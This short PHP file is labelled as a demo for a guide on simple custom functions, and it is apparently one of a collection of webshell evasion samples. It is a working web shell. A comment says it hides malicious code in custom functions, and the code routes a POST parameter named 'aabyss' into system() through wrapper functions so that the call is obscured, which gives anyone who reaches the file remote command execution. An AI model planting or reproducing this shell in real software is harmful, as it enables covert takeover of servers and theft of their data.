<?php
// Demo for Guide 10.1 Simple Custom Functions | 手册 10.1 简单自定义函数
// 将恶意代码隐藏在自定义函数中拼接执行
// 用法 Usage: POST aabyss=<command>
function out($b){
    return $b;
}
function zhixin($a){
    return system($a);
}
function post(){
    return $_POST['aabyss'];
}

function run(){
    return out(zhixin)(out(post()));
}

run();
